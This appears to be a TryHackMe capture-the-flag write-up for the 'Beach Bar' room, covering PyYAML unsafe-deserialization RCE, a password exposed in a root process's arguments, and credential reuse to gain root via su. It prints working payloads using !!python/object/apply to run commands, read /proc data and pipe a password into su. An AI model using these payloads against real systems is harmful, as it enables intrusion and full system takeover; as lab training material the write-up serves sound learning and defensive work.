# TryHackMe — Beach Bar Writeup

## Overview

A web application penetration test involving YAML injection, unsafe PyYAML deserialization leading to remote code execution, process enumeration to discover exposed credentials, and credential reuse to escalate to root.

---

## Step 1: Reconnaissance — Directory Enumeration

Standard initial web enumeration to map the application surface:

```bash
gobuster dir -u http://<TARGET_IP> \
  -w /usr/share/wordlists/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt \
  -x php,html,txt,bak,zip,sql,js \
  -t 50 \
  -o gobuster_results.txt
```

Identified a web application with a text input field that accepted user-supplied content.

---

## Step 2: YAML Injection Discovery

Testing the input field with a standard SQLi payload immediately produced an unusual error:

```
while scanning a quoted scalar
  in "<unicode string>", line 1, column 1:
    ' ORDER BY 1--
    ^
found unexpected end of stream
  in "<unicode string>", line 1, column 15:
    ' ORDER BY 1--
```

This confirmed the application was **parsing input as YAML before passing it to any SQL layer**. The `'` character was being interpreted as the opening of a YAML single-quoted scalar, and the parser failed because there was no closing `'`.

The processing chain was:

```
User input → YAML parser → application logic → (potentially SQL)
```

### Understanding the YAML Layer

YAML has its own quoting rules that interfere with typical injection payloads:

|Input|YAML Interpretation|Result|
|---|---|---|
|`test`|Plain scalar|Passes cleanly|
|`'`|Start of quoted scalar — no closing quote|Parse error|
|`' ORDER BY 1--'`|Valid single-quoted scalar|Passes YAML, reaches next layer|
|`"' OR 1=1 --"`|Double-quoted scalar containing the payload|Alternative approach|

Progressive testing to confirm the layers:

```
test             → works (baseline)
'                → YAML error (confirms YAML parsing)
'--              → YAML error
' ORDER BY 1--'  → passes YAML (closed the quote)
```

---

## Step 3: PyYAML Deserialization — Remote Code Execution

The application was using **PyYAML** to parse the input, and crucially, was using the unsafe `yaml.load()` function rather than `yaml.safe_load()`. PyYAML's `!!python/object/apply` tag allows arbitrary Python object construction during deserialization — effectively arbitrary code execution.

### Confirming RCE

```yaml
!!python/object/apply:builtins.eval ["__import__('os').popen('id').read()"]
```

**Result:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

RCE confirmed as `www-data`.

### Why This Works

`!!python/object/apply` is a PyYAML tag that instructs the parser to call a Python callable with the provided arguments. When `yaml.load()` processes this without restriction, it executes the embedded code at parse time. `yaml.safe_load()` does not support custom tags and would reject this entirely.

---

## Step 4: Credential Discovery — Process Enumeration

With code execution established, enumerated running processes to look for useful information:

```yaml
!!python/object/apply:builtins.eval ["__import__('os').popen('ps aux').read()"]
```

A root-owned process revealed an interesting command-line argument:

```
root  613  ...  /opt/beach-bar/jukeboxd/jukeboxd.py --stream-pass SunsetSpritz2024!
```

The `--stream-pass` argument was visible in the process list — exposing a password intended for a streaming service. Process command-line arguments are readable by all users via `/proc/<pid>/cmdline` and `ps aux`, making this a common source of credential disclosure.

### Confirming the Finding

```yaml
!!python/object/apply:builtins.eval ["open('/proc/613/environ','rb').read().replace(b'\\x00',b'\\n').decode(errors='replace')"]
```

Confirmed `SunsetSpritz2024!` was associated with the root-owned process.

---

## Step 5: Credential Reuse — Escalation to Root

The password `SunsetSpritz2024!` was labelled as a stream password, but the root process was running it — suggesting it may have been reused as the root account password.

Since the execution context was non-interactive (no controlling terminal for `su`), supplied the password via `stdin` using Python's `subprocess`:

```yaml
!!python/object/apply:builtins.eval ["__import__('subprocess').run(['su','-','root','-c','id'], input='SunsetSpritz2024!\\n', text=True, capture_output=True).stdout"]
```

**Result:**

```
uid=0(root) gid=0(root) groups=0(root)
```

### Reading the Root Flag

```yaml
!!python/object/apply:builtins.eval ["__import__('subprocess').run(['su','-','root','-c','cat /root/root.txt'], input='SunsetSpritz2024!\\n', text=True, capture_output=True).stdout"]
```

**Flag:** `THM{cr3d3nt14l_r3us3_4t_th3_b34ch_b4r}`

---

## Exploitation Chain

```
YAML injection (input field)
    ↓
PyYAML unsafe deserialization (yaml.load)
    ↓
Remote code execution as www-data
    ↓
Process enumeration (ps aux)
    ↓
Credential disclosure (--stream-pass in process arguments)
    ↓
Credential reuse (stream password = root password)
    ↓
Root shell via su with stdin password supply
```

---

## Vulnerability Summary

|Vulnerability|Location|Impact|
|---|---|---|
|Unsafe PyYAML deserialization|YAML input field|RCE as www-data|
|Information disclosure|Root process command-line args|Password exposed to all users|
|Credential reuse|Root account|Full system compromise|

---

## Key Takeaways

- **`yaml.load()` without `Loader=yaml.SafeLoader` is dangerous** — always use `yaml.safe_load()`. The `!!python/object/apply` tag is the most common PyYAML exploitation primitive.
- **Process arguments are public** — anything passed as a command-line argument is visible to all users via `ps aux` and `/proc/<pid>/cmdline`. Never pass passwords as CLI arguments; use environment variables or config files with restricted permissions.
- **YAML errors are informative** — an unexpected YAML parse error on a text field immediately signals a YAML injection surface worth investigating.
- **Non-interactive `su`** — when you have code execution but no TTY, use `subprocess.run()` with `input=` to supply passwords to stdin rather than attempting interactive authentication.
- **Credential reuse is consistently effective** — passwords found in one context (a service credential) are frequently reused for system accounts. Always try discovered passwords against `su`, SSH, and sudo.